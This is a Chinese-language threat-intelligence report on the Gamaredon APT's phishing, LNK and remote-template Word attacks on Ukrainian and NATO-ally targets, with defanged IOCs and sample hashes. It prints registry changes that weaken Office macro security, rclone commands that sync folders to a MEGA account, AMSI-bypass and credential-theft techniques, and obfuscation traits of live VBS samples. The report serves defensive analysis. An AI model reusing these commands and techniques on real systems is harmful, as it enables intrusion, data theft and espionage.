# [APT] Gamaredon借伪装公文LNK快捷方式与远程模板Word诱饵攻击乌政军

* **攻击类型**：国家级 APT 鱼叉钓鱼与文档/快捷方式武器化渗透（伪造乌克兰安全局/国防部/无人机供应商公文与采购通知 + 压缩包/HTML 走私诱导双扩展名 `.lnk` 执行 `mshta.exe` + 远程模板 Word 文档利用 `CVE-2017-0199` 与 `Normal.dotm` 注入 + Outlook OTM 内部鱼叉扩散 + U 盘与涉密文档/IM 全量窃密）
* **活跃时间与地区**：2013 年起持续活跃，重点涵盖 2020 年 6 月披露的 Outlook/Office 武器化链、2022–2023 年全面技术演进（ESET 2024 年 9 月白皮书）及 2022 年 12 月–2023 年 1 月 EclecticIQ 披露的三起定向案件；本地实样捕获于 2025-11-25 与 2025-12-19 · 乌克兰政府机构、乌克兰安全局（SSU）、军工无人机供应链（Culver Aviation）以及拉脱维亚国防部等北约东翼盟国（2022 年 4 月与 2023 年 2 月曾面向保加利亚、拉脱维亚、立陶宛与波兰政府机构发起鱼叉钓鱼） · 关键定量指标：2022 年 11 月 1 日至 2023 年 12 月 31 日期间，ESET 监测到乌克兰境内超过 **1,000** 台独立主机遭攻击；PteroPSLoad 累计演化出 **11** 个 URI 版本
* **涉事软件与样本**：
  * **归因组织与别名**：俄罗斯联邦安全局（FSB）第 18 信息安全中心关联组织 **Gamaredon**（又名 `Aqua Blizzard`、`Primitive Bear`、`Trident Ursa`、`Armageddon`、`UAC-0010`，据信驻于克里米亚）
  * **恶意家族与工具链**：
    * 武器化与内部扩散：`Outlook VBA (.otm)` 模块、`CodeBuilder`（.NET 与 VBScript 宏/远程模板注入器）、`PteroDoc`（修改 `.doc`/`.docx` `AttachedTemplate` 属性，2023 年 2 月停用）、`PteroTemplate`（篡改 `Normal.dotm` 注入 `document_close` 事件宏）、`PteroLNK`（VBScript 与 PowerShell v1–v4）、`PteroDig`（劫持桌面 `.exe` 快捷方式）
    * 下载器与释放器：`PteroPSLoad`（11 个 URI：`ps.php`、`pst.php`、`put.php`、`past.php`、`time.php`、`slot.php`、`index.php`、`new.php`、`post.php`、`account.php`、`power.php`）、`PteroX`、`PteroSand`、`PteroDash`、`PteroRisk`、`PteroCDrop`、`PteroPowder`
    * 窃密与远控载荷：`Harvesterx64.dll`、`PteroPSDoor`（variant 1/2，v7051–v7208）、`PteroVDoor`（v6004/v6005）、`PteroScreen`、`PteroSteal`、`PteroCookie`、`PteroSig`、`PteroGram`、`PteroBleed`、`PteroScout`、`PteroPShell`、`PteroSocks`（AMSI 绕过 + 反向 SOCKS）、`PteroClone`（`rclone` 同步 MEGA 云盘）、`ReVBShell`
  * **利用漏洞与诱饵载体**：`CVE-2017-0199`（Word 无宏远程模板代码执行）、双扩展名快捷方式（`.docx.lnk`、`.rtf.lnk`）、TAR/RAR/ZIP/7z 归档、HTML 走私附件、`Normal.dotm` 默认模板
  * **基础设施与代表性哈希**：
    * EclecticIQ 案例：`admou[.]org`（发信域与载荷域，如 `https://admou[.]org/29.11_mou/presented[.]rtf`）、`hxxp://194[.]180[.]174[.]203/23[.]01/mo/baseball[.]DjVu`、`hxxp://194[.]180[.]174[.]158/18[.]01/released[.]rtf`、`council7[.]artupora[.]ru`（`CVE-2017-0199` 远程模板）、`AS 39798`（MivoCloud SRL）、`AS14061`（DigitalOcean）、`AS 207713`（Global Internet Solutions LLC）、`reg[.]ru`
    * ESET 工具示例（SHA-1）：`PteroDoc`（`B2B58CEF19546B2D2284B2EB5F22B6D8FDB94D4E`）、`PteroTemplate`（`16FD6CBA3F13CC5B195CD6C0DD33BBF08CD0FE39` / `9A6B36E6CAD9156EA6E09DE740D3F1CCB6816F87`）、`PteroDash`（`FEA57A486EB4BDAC5E7D59C9958C42293A5ABE12`）、`PteroLNK VBS`（`7793282401B134077E70217B55B0C4B45850D119`）、`PteroLNK PS`（`E537DEAF...` / `801A9B08...` / `44C720AE...` / `49CF239A...`）、`Outlook VBA`（`6F75F2490186225C922FE605953038BDEB537FEE`）、`CodeBuilder`（`DFC941F365E065187B5C4A4BF42E770035920856`）、`PteroSocks`（`D58BFB39969F28698F90BF2E8782057E2F83C2DF`，回连 `80.90.181[.]107:4000-4100`）、`ReVBShell`（`5BEFC01A3771E61151224E18F926226FF7FD4A40`，回连 `5.181.156[.]109:7070`）；`No-IP` 免费域（`hopto.org`、`ddns.net`、`myftp.biz`）
    * 本地关联样本哈希与总库路径：
      * `Gamaredon-GamaWiper`（`loader.vbs`，SHA-256 `695943de9ea405a950d6371dfebaeb85b4e984c7770c55705e12f2b535d3cf78`）| 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Gamaredon-GamaWiper_695943de9ea4_695943de9ea405a950d6371dfebaeb85b4e984c7770c55705e12f2b535d3cf78.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Gamaredon-GamaWiper_695943de9ea405a9.vbs`
      * `Gamaredon-Pterodo`（`payload.vbs`，SHA-256 `18b2956ceea0e45e2183dc1590fb306f9431943ed612e110af508d819d2ffd67`）| 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Gamaredon_(Pterodo_Aqua_Blizzard_18b2956ceea0_18b2956ceea0e45e2183dc1590fb306f9431943ed612e110af508d819d2ffd67.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Gamaredon_(Pterodo_Aqua_Blizzard_18b2956ceea0e45e.vbs`（C2 `hxxp://77[.]110[.]107[.]165` 与 `hxxps://broken-dust-20eb[.]bnxaz24270[.]workers[.]dev`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：政军公文与军工供应链鱼叉投递及 Outlook 内部扩散

* **行为序列与强迫交互**：
  1. **定向鱼叉三起典型实战案例（EclecticIQ 披露）**：
     * **案例 1（2023 年 1 月 23 日 · 乌克兰安全局 SSU）**：攻击者向乌克兰安全局发送带 `.tar` 压缩包附件的钓鱼邮件，压缩包内藏恶意 `.lnk` 快捷方式文件。
     * **案例 2（2022 年 12 月 12 日 · 军用无人机供应商 Culver Aviation）**：针对向乌军提供无人机的乌克兰航空企业 Culver Aviation，投递含该公司 CEO 姓名、企业邮箱与公司头衔的乌克兰语 Word 钓鱼文档。
     * **案例 3（2023 年 1 月 18 日 · 拉脱维亚国防部与北约盟国）**：利用此前关联域名 `admou[.]org` 冒充乌克兰国防部向拉脱维亚国防部（MoD）及英语北约盟友发送英文与拉脱维亚语钓鱼邮件，附件采用经过混淆升级的 HTML 走私页面。
  2. **已失陷邮箱二次群发（ESET 披露 Outlook VBA 模块）**：在既有受害终端上，Gamaredon 通过 VBScript 结束 `Outlook` 进程、降低注册表宏安全级别并保存恶意 `.otm`（Outlook VBA 项目）文件，以 `/altvba <OTM filename>` 参数重拉 Outlook；在 `Application.Startup` 事件触发后，自动向受害者通讯录全部联系人、同组织全部成员或指定清单群发带远程模板 `.docx` 或 `.lnk` 附件的内部钓鱼邮件（早期俄语文本甚至出现编码乱码）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（EclecticIQ 案例 2 与案例 3 诱饵内容描述）】**
> * 案例 2 乌克兰语 Word 诱饵内含 Culver Aviation 公司 CEO 姓名、企业邮箱地址及公司名称（以增强针对性可信度）。
> * 案例 3 邮件冒充乌克兰国防部（使用 `admou[.]org` 发信域），以英文及拉脱维亚语向拉脱维亚国防部及北约盟国发送诱饵。
>
> **【`PteroLNK` 制造的高诱惑双扩展名快捷方式名称（ESET 2022–2023 白皮书披露）】**
> * `.docx.lnk` / `.rtf.lnk` 双扩展名伪装，常用英文与乌克兰语诱饵文件名包括：`pornography`、`Login_Password`、`мобілізація`（意为：动员）、`записи_розмов`（意为：通话记录）。

#### 阶段 2：HTML 走私/压缩包解压诱点 LNK 与无宏 Word 远程模板加载

* **行为序列与强迫交互**：
  1. **HTML 走私与双扩展名 LNK 诱点**：在 2022–2023 年初期，受害者解压 TAR/RAR/ZIP/7z 压缩包后，文件夹内仅有一个冒充 PDF 或公文名称的 `.lnk` 快捷方式（如案例 3 中经 HTML 走私在浏览器本地解码组装并伪装为 PDF 文件的 `.lnk`）；受害者点击该 `.lnk` 后，即触发 Windows 合法组件 `mshta.exe` 访问远程 URL。
  2. **无宏 Word 漏洞利用（`CVE-2017-0199`）与远程模板注入**：打开案例 2 中的伪造 Word 文档时，无需启用任何宏，文档直接利用 `CVE-2017-0199` 向 `council7[.]artupora[.]ru` 请求远程模板并执行托管的恶意 HTA。
  3. **已感染文档反复触发保存弹窗诱导（`PteroTemplate`）**：在已被 `PteroDoc` 或 `PteroTemplate`（第一变体）感染的主机上，所有本地及共享文档被修改 `AttachedTemplate` 属性或注入 `document_close` 宏；受害者在关闭 Word 文档时，即便刚按 `Ctrl + S` 保存，宏自动附加远程模板会更改文档状态并**强制再次弹出 Word 保存确认框**，诱导用户确认保存从而将远控触发器永久写入文档流转给同事或外部协作方。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体弹窗文字原话（`PteroTemplate` 触发的保存弹窗为 Microsoft Word 原生文档变更保存提示）。

#### 阶段 3：`mshta.exe` 地理围栏载荷投递与多态脚本/注册表驻留

* **行为序列与强迫交互**：
  1. **地理围栏与防研究节点过滤**：在案例 1（`hxxp://194[.]180[.]174[.]203/23[.]01/mo/baseball[.]DjVu`）与案例 3（`hxxp://194[.]180[.]174[.]158/18[.]01/released[.]rtf`）中，恶意 `.lnk` 通过 `mshta.exe` 拉取伪装为 `.DjVu`/`.rtf` 的远程 HTA。服务端开启地理围栏，仅允许乌克兰真实 IP 下载并封锁乌克兰境内的 ExpressVPN 与 NordVPN 节点。
  2. **多态加载器接力与注册表分片隐蔽**：
     * 通用下载器（`PteroSand`、`PteroDash`、`PteroRisk`、`PteroPSLoad`）利用 `msxml2.xmlhttp` 或 `WinHttp.WinHttpRequest.5.1` 在 `User-Agent` 中回传主机名与系统盘卷序列号，从响应体剥离随机 `&&` / `--` / `**` 分隔符后在内存中解码执行 VBScript，或以卷序列号作密钥 XOR 解密 PE/VBS（通过 `MSScriptControl.ScriptControl.1` 执行）；
     * `PteroPSLoad`（`new.php` / `post.php` / `account.php`）将编排脚本写入环境变量 `Include` 或 `HKCU\Printers` 随机键值，并一度下载合法 `cloudflared.exe`（至 `%LOCALAPPDATA%\Logic\cloudflared.exe`）或 `ngrok` 建立隧道；
     * 本地实测的 2025-11 与 2025-12 VBS 实样（`18b2956c` 与 `695943de`）延续同一多态路线，使用 `on error resume next` + 海量垃圾循环 + 分片字符串重构 + `ExecuteGlobal` 与 `RegRead` 维持持久执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案。

#### 阶段 4：全渠道凭据/聊天/涉密文档窃密、反取证与跨介质扩散

* **行为序列与强迫交互**：
  1. **涉密文档、U 盘与桌面快捷方式全面武器化**：`PteroDoc` 遍历本地/可移动/网络磁盘武器化所有 `.doc`/`.docx`；`PteroLNK` 通过 WMI（`select * from win32_logicaldisk where mediatype=null`）持续监测并感染新接入 U 盘；`PteroDig` 篡改桌面指向 `.exe` 的无参快捷方式，改为经 `powershell.exe` 先启动原程序再运行后台下载器。
  2. **专项通信软件与浏览器凭据收割**：
     * `PteroSteal` 与 `PteroCookie` 使用 `[System.Security.Cryptography.ProtectedData]::Unprotect`（DPAPI）解密 Chrome、Edge、Opera 的 `Login Data`/`Cookies`（搭配 `Local State`）、Firefox `key3.db`/`key4.db`/`logins.json`/`cookies.sqlite`、邮件客户端 The Bat!（`Account.CFN`）及 Outlook 注册表 IMAP 密码；
     * `PteroSig` 终止 Signal 并打包 `%APPDATA%\Signal\sql\db.sqlite` 与 `config.json` 密钥上传；
     * `PteroGram` 窃取 `%APPDATA%\Telegram Desktop\tdata` 后强杀进程并**删除受害者本地全部 `tdata` 目录**以独占会话；
     * `PteroBleed` 定向窃取浏览器 IndexedDB 中包含 Telegram、WhatsApp、**乌克兰军方系统与乌政府 Webmail 服务**标识的目录数据；
     * `PteroPSDoor`（创建随机测试文件诱导 C2 下发指令）、`PteroVDoor`（上传含 `"This is a test."` 的测试文件）、`PteroScreen`（每分钟或单次截屏）及 `PteroScout`（`SELECT * FROM AntiVirusProduct`、内存与软件清单侦察）持续外传；
     * `PteroSocks` 修补 `MpOav.dll` `DllGetClassObject` 与调用 `AmsiUtils.Uninitialize` 绕过 AMSI 并建立加密反向 SOCKS 代理（`80.90.181[.]107:4000-4100`）；`PteroClone` 利用 `rclone` 将 `SendTo` 与 `Startup` 同步至 MEGA 云盘。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案。

---

### 真实样本静态逆向与代码对抗特征

* **专用下载器 URI 路由指纹与 HTTP 载荷解析协议（ESET 2022–2023 白皮书）**：
  * **URI 协议识别**：`PteroPSLoad` 依据响应体首字符分流——`http` 开头则下载 XOR 加密 PE 落盘 `%TEMP%\*.exe` 执行；`!` 开头则去掉 `!` 后交由 `Invoke-Expression` 执行 PowerShell 命令；其余则作为自定义加密 VBScript 用系统盘卷序列号 XOR 解密后由 `MSScriptControl.ScriptControl.1` 执行。
  * **Office 安全降级注册表键（`CodeBuilder` / `PteroDoc` / `PteroTemplate`）**：
    ```text
    HKCU\Software\Microsoft\Office\<WordVersion>\Word\Security\AccessVBOM = 1
    HKCU\Software\Microsoft\Office\<WordVersion>\Word\Security\VBAWarnings = 1
    删除 HKCU\Software\Microsoft\Office\<WordVersion>\Common\Internet\Server Cache 下全部子键
    ```
  * **U 盘检索 WMI 查询（`PteroLNK`）与 `PteroClone` `rclone` 同步命令行**：
    ```sql
    select * from win32_logicaldisk where mediatype=null
    ```
    ```text
    sync mega:<pc_name> %APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup --no-console
    sync %APPDATA%\Microsoft\Windows\SendTo mega:<pc_name>-d --no-console
    ```
* **脚本多层字符替换混淆（`PteroLNK` 实样 `7793282401B134077E70217B55B0C4B45850D119`）**：
  * 脚本内嵌调度器、LNK 释放器与下载器三大模块块：前两块经 Base64 编码，编码内层及调度器正文进一步将特定字母替换为随机序列（如 `u` 替换为 `%L90#`、`n` 替换为 `#E7H2`、`o` 替换为 `}Q@45`），运行期动态还原后执行；变量与函数名全量随机化。
* **本地实测 VBS 样本字节级取证（`695943de` 与 `18b2956c`）**：
  * **`695943de9ea405a950d6371dfebaeb85b4e984c7770c55705e12f2b535d3cf78`（`loader.vbs`，26,235 字节）**：明文 VBS（头魔数 `6f6e206572726f72` 即 `on error`），首行设置 `on error resume next`，采用 `adodb` + `.str` + `eam` 分片拼接、`Int((UBound(...)+1)*Rnd())` 与 `Loop` 死代码插花，调用 `.setRequestHeader`、`.Close`、`.nodetypedvalue` 等 MSXML/ADODB 对象方法，尾部通过 `ExecuteGlobal(latchKO5)` 执行运行时还原出的代码（当前字节中 `urls` 为空、无擦除指令）。
  * **`18b2956ceea0e45e2183dc1590fb306f9431943ed612e110af508d819d2ffd67`（`payload.vbs`，108,103 字节）**：全可读 VBS（`printable_ratio = 1.0`），以 `<英文词><3位随机字符>` 命名变量（`justr9n`、`craner4R`、`admittedCEp`、`indignantn1t`），通过 `for ... to 174` / `Randomize` / `losskDn(Int((UBound(losskDn)+1)*Rnd()))` 构造 105 KB 垃圾空转循环，尾部通过 `CreateObject(shortestWc9).RegRead(anyhowE4m)` 读取注册表并以 `examDf1.setRequestHeader` 向 `hxxp://77[.]110[.]107[.]165` 与 `hxxps://broken-dust-20eb[.]bnxaz24270[.]workers[.]dev` 发起通信。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [ESET: Cyberespionage the Gamaredon way](https://web-assets.esetstatic.com/wls/en/papers/white-papers/cyberespionage-gamaredon-way.pdf)
  * [ESET WeLiveSecurity: Gamaredon group grows its game](https://www.welivesecurity.com/2020/06/11/gamaredon-group-grows-its-game)
  * [EclecticIQ: Three Cases of Cyber Attacks on the Security Service of Ukraine by Gamaredon](https://blog.eclecticiq.com/three-cases-of-cyber-attacks-on-the-security-service-of-ukraine-and-nato-allies-likely-by-russian-state-sponsored-gamaredon)
* **真实下载样本**：
  * `Gamaredon-GamaWiper`（`loader.vbs`）| SHA-256：`695943de9ea405a950d6371dfebaeb85b4e984c7770c55705e12f2b535d3cf78` | 来源：`MalwareBazaar` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Gamaredon-GamaWiper_695943de9ea4_695943de9ea405a950d6371dfebaeb85b4e984c7770c55705e12f2b535d3cf78.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Gamaredon-GamaWiper_695943de9ea405a9.vbs`
  * `Gamaredon-Pterodo`（`payload.vbs`）| SHA-256：`18b2956ceea0e45e2183dc1590fb306f9431943ed612e110af508d819d2ffd67` | 来源：`MalwareBazaar` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Gamaredon_(Pterodo_Aqua_Blizzard_18b2956ceea0_18b2956ceea0e45e2183dc1590fb306f9431943ed612e110af508d819d2ffd67.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Gamaredon_(Pterodo_Aqua_Blizzard_18b2956ceea0e45e.vbs`
